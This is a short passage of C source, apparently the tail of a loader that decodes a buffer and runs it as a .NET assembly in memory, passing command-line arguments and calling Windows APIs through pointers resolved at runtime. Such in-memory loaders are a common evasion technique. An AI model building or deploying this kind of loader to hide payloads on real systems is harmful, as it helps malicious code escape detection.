                    wargv = pCommandLineToArgvW(wide_cmd, &argc);
                execute_dotnet(decoded, decoded_size, argc, wargv);
            }
        } else {
            execute_dotnet(decoded, decoded_size, 0, 0);
        }
    }
    if (pfflush && pAcrtIobFunc) pfflush(pAcrtIobFunc(1));
    if (pfree) {
        if (cmd) pfree(cmd);
        if (buf_a) pfree(buf_a);
        if (buf_b) pfree(buf_b);
        if (decoded) pfree(decoded);
        if (wide_scratch) pfree(wide_scratch);
    }
    if (pExitProcess) pExitProcess(0);
}
